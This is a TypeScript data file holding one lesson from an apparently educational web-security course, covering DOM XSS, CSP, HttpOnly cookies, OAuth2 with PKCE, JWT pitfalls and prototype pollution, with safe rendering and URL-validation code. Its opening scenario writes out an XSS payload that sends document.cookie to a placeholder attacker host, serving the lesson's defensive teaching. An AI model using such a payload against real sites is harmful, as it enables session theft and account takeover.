import type { ConceptLesson } from '../../types/schema';

export const CH14_LESSONS: ConceptLesson[] = [
  {
    id: 'LES-14-01',
    chapterId: 'CH14',
    order: 1,
    title: 'Web Security: DOM XSS, Strict CSP, OAuth2 + PKCE, JWT Pitfalls & Prototype Pollution',
    tier: 'advanced',
    classification: 'core',
    readingMinutes: 6,
    standardsTags: ['W3C', 'WHATWG', 'Community Pattern'],
    prerequisites: ['LES-09-01', 'LES-10-01', 'LES-11-01'],
    openingProblem: {
      scenario: 'A search results page writes `banner.innerHTML = "Results for " + q`. An attacker shares `?q=<img src=x onerror=fetch("https://evil.example/?c="+document.cookie)>`; if a session token is readable by JavaScript, a visitor who clicks the link can expose it!',
      question: 'Which layered defenses reduce DOM XSS and limit the impact of a stolen token?',
      reveal: '1. **Render untrusted strings as text** with `textContent`; never inject raw untrusted HTML. 2. **Use a restrictive CSP** (for example `script-src \'self\'`) as defense in depth. 3. **Use `HttpOnly; Secure; SameSite=Lax` cookies** so JavaScript cannot read the session cookie. 4. **Use OAuth2 Authorization Code + PKCE** for SPAs and avoid long-lived bearer JWTs in `localStorage`.',
    },
    whatItIs: 'Defense-in-depth browser security rests on five pillars:\n- **DOM XSS Prevention:** Keep data as *text* (`textContent`, `createElement`), NEVER untrusted HTML (`innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, `srcdoc`, or unvalidated `javascript:` URLs in `href`). If rich HTML is truly required, sanitize with a maintained library (DOMPurify) + Trusted Types.\n- **Content Security Policy (CSP):** HTTP response header restricting script/style/connect/frame origins so injected inline scripts fail closed.\n- **CSRF & Cookies:** `SameSite=Lax`/`Strict` + anti-CSRF tokens on state-changing requests (`POST`/`PUT`/`DELETE`).\n- **Prototype Pollution:** Use a validated schema, `Map`, or a null-prototype object for external dictionaries; use `Object.hasOwn()` for own-property checks, not as a pollution defense by itself.\n- **OAuth2 + PKCE & JWT Discipline:** SPAs use **Authorization Code Flow + PKCE** (`code_verifier` → SHA-256 `code_challenge`, preventing intercepted authorization codes). Note **JWTs are Base64URL-*encoded* (publicly readable!), NOT encrypted** — never put passwords/secrets in payloads, always verify signatures server-side, and avoid storing long-lived bearer JWTs in `localStorage` (prefer `HttpOnly` session cookies via BFF)!',
    whyItExists: 'Raw HTML injection or a leaked bearer token can compromise signed-in accounts. Layered controls (`textContent` for untrusted text + CSP + `HttpOnly` cookies + `SameSite`) reduce the chance that one mistake causes total account takeover.',
    internals: 'Note two classic header misconceptions: (1) CSP set via `<meta http-equiv>` cannot enforce `frame-ancestors` or `report-uri` — configure real HTTP response headers! (2) URL validation must check the **parsed protocol** (`new URL(raw, base).protocol === "https:"`), because `"javascript:alert(1)"` passes naive `.includes()` checks!',
    doodle: {
      speaker: 'vault',
      mood: 'warn',
      speech: 'A JWT payload is just Base64 text — anyone can decode it! Never stash secrets inside it or inside localStorage.',
      caption: 'Vault enforces layered defenses: textContent, strict CSP, HttpOnly cookies, and OAuth2 + PKCE.',
    },
    examples: [
      {
        id: 'EX-L14-01-A',
        label: 'Safe Text Rendering + Strict URL Protocol Allowlist',
        role: 'realistic',
        language: 'js',
        runtimeLabel: 'Browser Security (OWASP)',
        verification: 'spec_reasoned_browser',
        code: `// ✅ Safe: browser treats input purely as inert characters (never parses HTML!)
function showBanner(el, query) {
  el.textContent = \`Results for: \${query}\`;
}

// ✅ Safe link validation: allow ONLY https: / http: (blocks javascript: & data:!)
function safeHref(raw) {
  try {
    const parsed = new URL(raw, window.location.origin);
    return parsed.protocol === 'https:' || parsed.protocol === 'http:' ? parsed.href : '#';
  } catch {
    return '#';
  }
}`,
        caption: 'Treat ALL URL params, API fields, and user inputs as untrusted data — parse protocols explicitly and render via textContent.',
        annotations: [
          { line: 3, note: 'textContent escapes <, >, and quotes natively — even <img onerror=...> renders harmlessly as plain text.' },
          { line: 9, note: 'Uses standard URL parser (never regex!) to normalize whitespace and obfuscated casing.' },
          { line: 10, note: 'Rejects javascript:, vbscript:, and data: URIs completely.' },
        ],
      },
    ],
    whenToUse: [
      'Render untrusted values with `textContent`; use restrictive CSP headers + `frame-ancestors \'none\'` + `X-Content-Type-Options: nosniff` + `Referrer-Policy` + HSTS as defense in depth.',
      'Use OAuth2 Authorization Code + PKCE (and BFF `HttpOnly` cookies when possible).',
    ],
    whenNotToUse: [
      'Never use `unsafe-inline` / `unsafe-eval` in CSP scripts, never trust `localStorage` for sensitive auth tokens, and never assume JWTs encrypt payloads.',
    ],
    alternatives: [
      { name: 'Automated CI sink scanner (like Trace scripts/validate-content.mjs)', tradeoffs: 'Fails builds immediately the moment any PR introduces `eval`, `innerHTML`, or `srcdoc`.' },
    ],
    commonMistakes: [
      'Validating `href` with `raw.startsWith("http")` (bypassed or buggy with mixed schemes/relative URLs — parse with `new URL()`!).',
      'Setting `frame-ancestors` inside a `<meta>` CSP tag (ignored by browsers — must be an HTTP header!).',
      'Trusting client-side role checks (`if (user.isAdmin) showDelete()`) without enforcing authorization server-side!',
    ],
    edgeCases: [
      'Third-party CDN `<script>` tags should pin versions and carry Subresource Integrity (`integrity="sha384-..." crossorigin="anonymous"`).',
    ],
    realWorldUse: 'Trace itself ships zero `innerHTML`/`eval`/`unsafe-inline` across 90+ source files with strict CSP configs for Cloudflare, Vercel, Apache, and Nginx.',
    crossCutting: {
      security: 'Client-side checks improve UX only; real authentication, authorization, rate limiting, and validation MUST run on the server.',
    },
    linkedQuestionIds: ['MCQ-14-01', 'MCQ-14-02', 'DEBUG-14-01', 'CONCEPT-14-01'],
    revisionSummary: [
      'Stop DOM XSS: `textContent` only + `new URL()` protocol allowlist + strict CSP HTTP header.',
      'Store auth in `HttpOnly; Secure; SameSite` cookies; use OAuth2 + PKCE (JWTs are encoded, NOT encrypted).',
      'Block `__proto__`/`constructor`/`prototype` keys; enforce authz server-side always.',
    ],
    sources: ['SRC-OWASP-DOMXSS', 'SRC-W3C', 'SRC-MDN'],
  },
];
